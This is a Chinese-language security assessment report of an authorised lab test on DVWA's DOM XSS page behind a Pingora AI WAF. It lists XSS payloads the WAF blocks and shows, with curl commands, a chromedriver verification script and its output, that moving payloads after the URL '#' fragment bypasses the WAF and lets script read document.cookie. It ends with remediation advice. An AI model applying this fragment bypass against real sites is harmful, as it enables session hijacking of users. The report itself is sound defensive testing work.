# DVWA DOM XSS WAF 评估报告（当前状态）

## 1. 目标与授权

- 目标：`http://192.168.123.172/dvwa/vulnerabilities/xss_d/`
- 授权引用：目标与 WAF 均属用户自有，聊天中明确授权测试；范围仅限该主机该路径
- 测试时间：2026-12-12
- 测试环境：DVWA，前置 Pingora AI WAF，`security=low`
- 登录凭据：`admin / password`（用户提供）
- 说明：DVWA 的 DOM XSS 页面本身按设计存在漏洞；本报告记录 **WAF 当前仍被绕过的问题**。

## 2. 结论

- WAF 能拦截**直接放在查询参数**里的 XSS payload（403）。
- 但把同一个 payload 放到 **URL fragment（`#` 之后）**，WAF 完全看不到，DOM XSS 正常执行。
- 已用无头 Chromium 验证：`<script>`、`<img onerror>` 均可执行，且可读取 `document.cookie`。

## 3. 环境与登录

| 项 | 值 |
| --- | --- |
| Web | Apache 2.4.23 (Win32) / PHP 5.4.45 |
| 应用 | DVWA，`security=low` |
| WAF | Pingora，AI 检测；拦截页 `403 Request blocked by WAF.` |
| 系统 | Windows，主机名 `HIMOBRINE` |

登录：GET `/dvwa/login.php` 取 `user_token` → POST 登录；`security=low` 通过 Cookie 设置。

页面前端逻辑（漏洞点）：

```javascript
if (document.location.href.indexOf("default=") >= 0) {
    var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
    document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
}
```

`document.location.href` 包含 `#fragment`，而 fragment **不会发送到服务器**。

## 4. WAF 直接拦截（403）

| payload | 结果 |
| --- | --- |
| `?default=<script>alert(1)</script>` | 403 |
| `?default=<img src=x onerror=alert(1)>` | 403 |
| `?default=<svg onload=alert(1)>` | 403 |
| `?default=<details open ontoggle=alert(1)>` | 403 |
| `?default=<iframe src=javascript:alert(1)>` | 403 |
| `<ScRiPt>` / `<script >` / `<img/src=...>` | 403 |
| `?default=javascript:alert(1)` / `%3Cscript%3E` | 403 |
| 属性注入 `' onmouseover='alert(1)`、`' autofocus onfocus=...` | 403 |
| 正常 `<b>hello</b>` / `<img src=x>` | 403（对 `<` 一律拦截） |

## 5. Fragment 绕过（核心）

把 payload 放在 `#` 后：

```text
?default=English#<script>document.title='FRAG1_OK'</script>
#default=<script>document.title='FRAG2_OK'</script>
?default=English#<img src=x onerror=document.title='FRAG3_OK'>
```

无头 Chromium（chromedriver）实测：

| 用例 | 期望 | 实际标题 |
| --- | --- | --- |
| 基线 `?default=English` | 正常 | DVWA 标题 |
| 直接 `?default=<script>...` | 403 | `403 Forbidden`（未执行） |
| `?default=English#<script>...` | FRAG1_OK | **`FRAG1_OK`** |
| `#default=<script>...` | FRAG2_OK | **`FRAG2_OK`** |
| `#<img src=x onerror=...>` | FRAG3_OK | **`FRAG3_OK`** |
| `#<script>document.title='COOKIE_'+document.cookie.length</script>` | COOKIE_ | **`COOKIE_50`** |

`COOKIE_50` 说明脚本可读取 `document.cookie`（含 PHPSESSID / security），可导致会话劫持。

curl 对照：

```text
直接 ?default=<script>...      -> HTTP 403
fragment ?default=English#<script>... -> HTTP 200（服务器收不到 # 之后的内容）
```

## 6. 影响

- DOM XSS 可执行任意 JavaScript。
- 可读取 `document.cookie`，窃取登录会话（会话劫持）。
- 可冒用当前用户发起操作（CSRF/账号操作）。
- WAF 无法检测 fragment，属于网络层防护的固有盲区。

## 7. 复现

```bash
# 基线（200）
curl -s -b dvwa.jar "http://192.168.123.172/dvwa/vulnerabilities/xss_d/?default=English"

# 直接 payload（WAF 403）
curl -s -o /dev/null -w "%{http_code}\n" -b dvwa.jar \
  --get --data-urlencode "default=<script>alert(1)</script>" \
  "http://192.168.123.172/dvwa/vulnerabilities/xss_d/"

# fragment 绕过（200，浏览器执行）
# 浏览器打开：
# http://192.168.123.172/dvwa/vulnerabilities/xss_d/?default=English#<script>document.title='FRAG1_OK'</script>
# http://192.168.123.172/dvwa/vulnerabilities/xss_d/#default=<script>document.title='FRAG2_OK'</script>
```

无头浏览器自动化见附录 A。

## 8. 修复建议

1. **应用侧（根因）**：不要用 `document.write` 拼接 `location.href`；使用 `textContent`、安全 DOM API，或对 `default` 做语言白名单（English/French/Spanish/German）。
2. **CSP**：禁止 inline script（`script-src 'self'`），即使 XSS 执行也无法加载外部脚本。
3. **Cookie 加固**：`HttpOnly` + `SameSite`，降低会话被 JS 读取的风险。
4. **WAF 局限说明**：fragment 不经过网络层，不能依赖 WAF 拦截 DOM XSS；需应用侧与浏览器侧防护配合。

## 9. 证据与脚本

| 文件 | 内容 |
| --- | --- |
| `report/dvwa_xss_dom_test.py` | 无头 Chromium 自动化验证（附录 A） |
| `report/dvwa_xss_dom_output.txt` | 执行结果（附录 B） |
| `report/dvwa_xss_dom_evidence.txt` | 直接 payload 403 vs fragment 200 |
| `report/report.md` | 本报告 |
| `report/report_dvwa_sqli_v1.md` | 上一版 SQLi 报告（归档） |

---

## 附录 A：验证脚本 `dvwa_xss_dom_test.py`

```python
#!/usr/bin/env python3
"""DVWA XSS (DOM) test with headless Chromium via chromedriver REST.

Checks:
  * direct ?default=<script> payload is blocked by the WAF;
  * the same payload placed in the URL fragment (#...) never reaches the WAF,
    the page JS reads document.location.href and document.write() executes it.

Outputs: report/dvwa_xss_dom_output.txt
"""
import json
import re
import subprocess
import time
import urllib.request

BASE = "http://192.168.123.172/dvwa/vulnerabilities/xss_d/"
OUT = "/root/Desktop/baji/report/dvwa_xss_dom_output.txt"
PORT = 9515


def http(method, path, data=None):
    url = f"http://127.0.0.1:{PORT}{path}"
    body = json.dumps(data).encode() if data is not None else None
    req = urllib.request.Request(url, data=body, method=method,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())


def get_phpsessid():
    text = open("/tmp/nj.jar").read()
    m = re.search(r"PHPSESSID\s+(\w+)", text)
    if not m:
        raise SystemExit("PHPSESSID not found in /tmp/nj.jar")
    return m.group(1)


def main():
    sessid = get_phpsessid()
    driver = subprocess.Popen(
        ["chromedriver", f"--port={PORT}", "--no-sandbox"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    time.sleep(1.5)
    try:
        caps = {"capabilities": {"alwaysMatch": {
            "browserName": "chrome",
            "goog:chromeOptions": {"args": [
                "--headless=new", "--no-sandbox", "--disable-gpu",
                "--disable-dev-shm-usage",
            ]},
        }}}
        sid = http("POST", "/session", caps)["value"]["sessionId"]

        # cookies can only be set for the current domain
        http("POST", f"/session/{sid}/url", {"url": "http://192.168.123.172/dvwa/login.php"})
        time.sleep(0.3)
        for c in (("PHPSESSID", sessid), ("security", "low")):
            http("POST", f"/session/{sid}/cookie", {"cookie": {
                "name": c[0], "value": c[1],
                "domain": "192.168.123.172", "path": "/",
            }})

        cases = [
            ("baseline", BASE + "?default=English", "DVWA"),
            ("direct_script", BASE + "?default=<script>document.title='DIRECT_OK'</script>", "403"),
            ("fragment_script", BASE + "?default=English#<script>document.title='FRAG1_OK'</script>", "FRAG1_OK"),
            ("fragment_default", BASE + "#default=<script>document.title='FRAG2_OK'</script>", "FRAG2_OK"),
            ("fragment_img", BASE + "?default=English#<img src=x onerror=document.title='FRAG3_OK'>", "FRAG3_OK"),
            ("fragment_cookie", BASE + "#default=<script>document.title='COOKIE_'+document.cookie.length</script>", "COOKIE_"),
        ]
        lines = []
        for name, url, expect in cases:
            http("POST", f"/session/{sid}/url", {"url": url})
            time.sleep(0.5)
            title = http("POST", f"/session/{sid}/execute/sync", {
                "script": "return document.title", "args": [],
            })["value"]
            ok = expect in (title or "")
            line = f"{name:18} expect={expect:8} title={title!r} {'PASS' if ok else 'NO'}"
            print(line)
            lines.append(line)

        http("DELETE", f"/session/{sid}")
        with open(OUT, "w") as fh:
            fh.write("# DVWA DOM XSS\n\n" + "\n".join(lines) + "\n")
        print("\nwritten:", OUT)
    finally:
        driver.terminate()
        try:
            driver.wait(timeout=5)
        except Exception:
            driver.kill()


if __name__ == "__main__":
    main()
```

## 附录 B：执行结果

```text
baseline           expect=DVWA     title='Vulnerability: DOM Based Cross Site Scripting (XSS) :: Damn Vulnerable Web Application (DVWA)' PASS
direct_script      expect=403      title='403 Forbidden' PASS
fragment_script    expect=FRAG1_OK title='FRAG1_OK' PASS
fragment_default   expect=FRAG2_OK title='FRAG2_OK' PASS
fragment_img       expect=FRAG3_OK title='FRAG3_OK' PASS
fragment_cookie    expect=COOKIE_  title='COOKIE_50' PASS
```